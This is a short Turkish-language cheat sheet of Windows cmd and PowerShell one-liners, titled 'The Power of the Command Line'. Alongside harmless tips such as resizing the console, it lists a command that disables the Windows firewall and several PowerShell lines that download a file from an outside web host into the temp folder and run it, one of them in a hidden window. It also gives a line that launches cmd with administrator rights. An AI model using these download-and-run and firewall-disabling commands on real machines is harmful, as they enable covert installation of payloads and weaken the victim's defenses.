# Komut Satırının Gücü

### cmd (command shell)

+ **Güvenlik duvarını devre dışı bırakma**

`netsh firewall set opmode mode=disable`

+ **Komut satırını boyutlandırma**

`mode con:cols=14 lines=1`

+ **Aktif kullanıcının şifresini değiştirme**

`net user %username% *`


### powershell

+ **Dosya indirme**

`windows + r : powershell (new-object System.Net.WebClient).DownloadFile('http://besimaltinok.com/filename','%TEMP%\yenismi');`

+ **İndirilen dosyayı çalıştırma**

`windows + r : powershell (new-object System.Net.WebClient).DownloadFile('http://besimaltinok.com/filename','%TEMP%\yenismi');Start-Process "%TEMP%\yenismi.exe"`

+ **İndirilen dosyayı çalıştırma (Gizli)**

`powershell -windowstyle hidden (new-object System.Net.WebClient).DownloadFile('http://besimaltinok.com/eskismi','%TEMP%\yenismi.exe'); Start-Process "%TEMP%\yenismi.exe"`

+ **Bir uygulamayı Admin yetkisinde çalıştırmak**

`powershell start-process cmd.exe -Verb runAs`